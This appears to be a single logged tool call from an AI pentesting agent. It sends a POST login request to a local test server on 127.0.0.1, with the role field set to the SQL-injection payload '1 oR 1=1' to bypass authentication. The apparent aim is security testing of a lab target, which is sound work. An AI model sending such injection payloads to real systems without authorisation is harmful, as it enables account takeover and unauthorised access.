# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, if role field is unquoted in SQL, oR bypass makes WHERE always true and returns a different response (possibly success:true with Set-Cookie)","directly_call_identifier":"login_role_unquoted_sql_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"username=emp\u0026password=x\u0026role=1 oR 1=1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

